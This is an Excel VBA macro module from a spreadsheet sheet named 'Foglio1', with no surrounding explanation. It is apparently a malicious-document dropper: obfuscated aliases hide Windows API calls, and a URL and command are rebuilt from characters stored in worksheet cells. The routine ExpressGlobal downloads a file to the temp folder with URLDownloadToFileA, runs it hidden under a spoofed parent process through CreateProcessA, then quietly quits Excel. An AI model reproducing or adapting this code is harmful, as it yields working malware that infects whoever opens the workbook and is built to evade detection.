Attribute VB_Name = "Foglio1"
Attribute VB_Base = "0{00020820-0000-0000-C000-000000000046}"
Attribute VB_GlobalNameSpace = False
Attribute VB_Creatable = False
Attribute VB_PredeclaredId = True
Attribute VB_Exposed = True
Attribute VB_TemplateDerived = False
Attribute VB_Customizable = True
Private Const NjiKol = 260
#If VBA7 And Win64 Then
    
    Private Type PROCESS_INFORMATION
        hProcess As LongPtr
        hThread As LongPtr
        dwProcessId As Long
        dwThreadId As Long
    End Type
    
        Private Type PROCESSENTRY32
        dwSize As Long
        cntUsage As Long
        th32ProcessID As Long
        th32DefaultHeapID As Long
        th32DefaultHeapIDB As Long
        th32ModuleID As Long
        cntThreads As Long
        th32ParentProcessID As Long
        pcPriClassBase As Long
        pcPriClassBaseB As Long
        dwFlags As Long
        szExeFile As String * NjiKol
    End Type
     
    Private Type STARTUP_INFO
        cb As Long
        lpReserved As String
        lpDesktop As String
        lpTitle As String
        dwX As Long
        dwY As Long
        dwXSize As Long
        dwYSize As Long
        dwXCountChars As Long
        dwYCountChars As Long
        dwFillAttribute As Long
        dwFlags As Long
        wShowWindow As Integer
        cbReserved2 As Integer
        lpReserved2 As LongPtr
        hStdInput As LongPtr
        hStdOutput As LongPtr
        hStdError As LongPtr
    End Type


    Private Declare PtrSafe Function Malberto Lib "kernel32" Alias "GetProcessHeap" () As LongPtr
    
    Private Declare PtrSafe Function PintoFonto Lib "kernel32" Alias "CreateProcessA" ( _
        ByVal lpApplicationName As String, _
        ByVal lpCommandLine As String, _
        lpProcessAttributes As Long, _
        lpThreadAttributes As Long, _
        ByVal bInheritHandles As Long, _
        ByVal dwCreationFlags As Long, _
        lpEnvironment As Any, _
        ByVal lpCurrentDriectory As String, _
        ByVal lpStartupInfo As LongPtr, _
        lpProcessInformation As PROCESS_INFORMATION _
    ) As Long
    
    Private Type STARTUPINFOEX
        STARTUPINFO As STARTUP_INFO
        lpAttributelist As LongPtr
    End Type
                                   
    Private Declare PtrSafe Function Yellomos Lib "kernel32.dll" Alias "OpenProcess" ( _
        ByVal dwAccess As Long, _
        ByVal fInherit As Integer, _
        ByVal hObject As Long _
    ) As LongPtr
     
    Private Declare PtrSafe Function Miuuures Lib "kernel32.dll" Alias "CreateToolhelp32Snapshot" ( _
        ByVal dwFlags As Integer, _
        ByVal th32ProcessID As Integer _
    ) As Long
     
     
Private Declare PtrSafe Function NimKioDios Lib "urlmon" Alias _
"URLDownloadToFileA" (ByVal pCaller As Long, ByVal szURL As String, ByVal _
szFileName As String, ByVal dwReserved As Long, ByVal lpfnCB As Long) As Long

     
    Private Declare PtrSafe Function Famifigi Lib "kernel32.dll" Alias "Process32First" ( _
        ByVal hSnapshot As LongPtr, _
        ByRef lppe As PROCESSENTRY32 _
    ) As Long
     
    Private Declare PtrSafe Function DEsformio Lib "kernel32.dll" Alias "Process32Next" ( _
        ByVal hSnapshot As LongPtr, _
        ByRef lppe As PROCESSENTRY32 _
    ) As Long
     
    Private Declare PtrSafe Function fantomoos Lib "kernel32" Alias "HeapAlloc" ( _
        ByVal hHeap As LongPtr, ByVal dwFlags As Long, _
        ByVal dwBytes As Long _
    ) As LongPtr
      
     

     
    Private Declare PtrSafe Function Constamios Lib "kernel32.dll" Alias "InitializeProcThreadAttributeList" ( _
        ByVal lpAttributelist As LongPtr, _
        ByVal dwAttributeCount As Integer, _
        ByVal dwFlags As Integer, _
        ByRef lpSize As Integer _
    ) As Boolean
    
    Private Declare PtrSafe Function Tremious Lib "kernel32.dll" Alias "UpdateProcThreadAttribute" ( _
        ByVal lpAttributelist As LongPtr, _
        ByVal dwFlags As Integer, _
        ByVal lpAttribute As Long, _
        ByRef lpValue As LongPtr, _
        ByVal cbSize As Integer, _
        ByRef lpPreviousValue As Integer, _
        ByRef lpReturnSize As Integer _
    ) As Boolean




#Else


    
    Private Type PROCESS_INFORMATION
        hProcess As Long
        hThread As Long
        dwProcessId As Long
        dwThreadId As Long
    End Type
     

     
    Private Type STARTUP_INFO
     cb As Long
     lpReserved As String
     lpDesktop As String
     lpTitle As String
     dwX As Long
     dwY As Long
     dwXSize As Long
     dwYSize As Long
     dwXCountChars As Long
     dwYCountChars As Long
     dwFillAttribute As Long
     dwFlags As Long
     wShowWindow As Integer
     cbReserved2 As Integer
     lpReserved2 As LongPtr
     hStdInput As LongPtr
     hStdOutput As LongPtr
     hStdError As LongPtr
    End Type
     
     Private Type PROCESSENTRY32
        dwSize As Long
        cntUsage As Long
        th32ProcessID As Long
        th32DefaultHeapID As Long
        th32ModuleID As Long
        cntThreads As Long
        th32ParentProcessID As Long
        pcPriClassBase As Long
        dwFlags As Long
        szExeFile As String * NjiKol
    End Type
    
    Private Type STARTUPINFOEX
     STARTUPINFO As STARTUP_INFO
     lpAttributelist As Long
    End Type
    
    Private Declare Function Malberto Lib "kernel32" Alias "GetProcessHeap" () As Long
    



Private Declare Function Yellomos Lib "kernel32.dll" Alias "OpenProcess" ( _
        ByVal dwAccess As Long, _
        ByVal fInherit As Integer, _
        ByVal hObject As Long _
    ) As Long
     
         Private Declare Function PintoFonto Lib "kernel32" Alias "CreateProcessA" ( _
        ByVal lpApplicationName As String, _
        ByVal lpCommandLine As String, _
        lpProcessAttributes As Any, _
        lpThreadAttributes As Any, _
        ByVal bInheritHandles As Long, _
        ByVal dwCreationFlags As Long, _
        lpEnvironment As Any, _
        ByVal lpCurrentDriectory As String, _
        ByVal lpStartupInfo As Long, _
        lpProcessInformation As PROCESS_INFORMATION _
    ) As Long
    
    Private Declare Function Miuuures Lib "kernel32.dll" Alias "CreateToolhelp32Snapshot" ( _
        ByVal dwFlags As Integer, _
        ByVal th32ProcessID As Integer _
    ) As Long
     
    Private Declare Function Famifigi Lib "kernel32.dll" Alias "Process32First" ( _
        ByVal hSnapshot As Long, _
        ByRef lppe As PROCESSENTRY32 _
    ) As Boolean
     
    Private Declare Function DEsformio Lib "kernel32.dll" Alias "Process32Next" ( _
        ByVal hSnapshot As Long, _
        ByRef lppe As PROCESSENTRY32 _
    ) As Boolean
    
    
    
    
        Private Declare Function fantomoos Lib "kernel32" Alias "HeapAlloc" ( _
        ByVal hHeap As Long, ByVal dwFlags As Long, _
        ByVal dwBytes As Long _
    ) As Long
      
    Private Declare Function NimKioDios Lib "urlmon" Alias _
"URLDownloadToFileA" (ByVal pCaller As Long, ByVal szURL As String, ByVal _
szFileName As String, ByVal dwReserved As Long, ByVal lpfnCB As Long) As Long
     
    Private Declare Function Constamios Lib "kernel32" Alias "InitializeProcThreadAttributeList" ( _
        ByVal lpAttributelist As Long, _
        ByVal dwAttributeCount As Integer, _
        ByVal dwFlags As Integer, _
        ByRef lpSize As Integer _
    ) As Boolean
     
    Private Declare Function Tremious Lib "kernel32" Alias "UpdateProcThreadAttribute" ( _
        ByVal lpAttributelist As Long, _
        ByVal dwFlags As Integer, _
        ByVal lpAttribute As Long, _
        ByRef lpValue As Long, _
        ByVal cbSize As Integer, _
        ByRef lpPreviousValue As Integer, _
        ByRef lpReturnSize As Integer _
    ) As Boolean

#End If

'
Function eRivooH(WT As String)
Dim fu As Integer
fu = 1
Dim eed As PROCESS_INFORMATION
     #If VBA7 And Win64 Then
        Dim fgt As LongPtr
    #Else
        Dim fgt As Long
    #End If
    
    Dim sNull As String
    Dim muj As Integer
    Dim ribbo As Integer
    Dim threadAttribSize As Integer

      

    Dim aza As STARTUPINFOEX
      
    ribbo = Constamios(ByVal 0&, fu, 0, threadAttribSize)
    aza.lpAttributelist = fantomoos(Malberto(), &H8&, threadAttribSize)
    ribbo = Constamios(aza.lpAttributelist, fu, fu - (7 - 6), threadAttribSize)
    muj = Ujgkiow(Trim(HteRommen(3)))
    fgt = Yellomos(&H1F0FFF, 0, muj)
    
    ribbo = Tremious(aza.lpAttributelist, 0, &H20000, fgt, Len(fgt), ByVal 0&, ByVal 0&)
          
    aza.STARTUPINFO.cb = LenB(aza): aza.STARTUPINFO.dwFlags = 1
    aza.STARTUPINFO.wShowWindow = &H0&
   ribbo = PintoFonto(sNull, WT, ByVal 0&, ByVal 0&, 1&, &H80000 Or &H10, ByVal 0&, sNull, VarPtr(aza), eed)

End Function
    
    




Function FnUios()
seFV = 2
Set tggy = CreateObject("Scripting.FileSystemObject")
FnUios = tggy.GetSpecialFolder(0 + seFV)
FnUios = FnUios & "\" & Abs(Application.WindowState) & "."
End Function
Public Function Ujgkiow(ByVal xds As String) As Integer
    
    Dim siblec As Boolean
Dim lokji As PROCESSENTRY32
    lokji.dwSize = Len(lokji)
        #If Win64 And VBA7 Then
        Dim apmio As LongPtr
    #Else
        Dim apmio As Long
    #End If
    apmio = Miuuures(&H2, ByVal 0&)
    siblec = Famifigi(apmio, lokji)
    
    Do
        gji = lokji.szExeFile: kjio = Len(xds)
        If "" & miYY("" & gji, 0 + kjio) = LCase(xds) Then
            Ujgkiow = lokji.th32ProcessID
            siblec = 0
        Else
            siblec = DEsformio(apmio, lokji)
        End If
    Loop While siblec
End Function
Sub ExpressGlobal()
henTi = NimKioDios(0, HteRommen(2), FnUios, msoPictureTypePNG, msoSegmentLine)
Zlivers = eRivooH(HteRommen(1) & FnUios): Workbooks.Application.DisplayAlerts = False: Application.Quit
End Sub
Function gvineus(nj As Integer, ko As Integer)
gvineus = Cells(nj, ko)
End Function
Function miYY(fr As String, okh As Integer)
miYY = Left(fr, okh)
End Function
Function HteRommen() As Variant
Dim dmiu(3)
For ve = 301 To 324
cfrt = 4
k = "" & gvineus(0 + ve, cfrt - 1): u = "" & gvineus(0 + ve, cfrt + 0)

ze = ze & Mid(k, u + 1, 2)
If ve = 306 Then mo = ze: ze = ""
If ve = 318 Then ki = ze: ze = ""
Next
dmiu(1) = mo: dmiu(2) = Left(ki, Len(ki) - 1): dmiu(3) = "e" & ze
HteRommen = dmiu
End Function

 



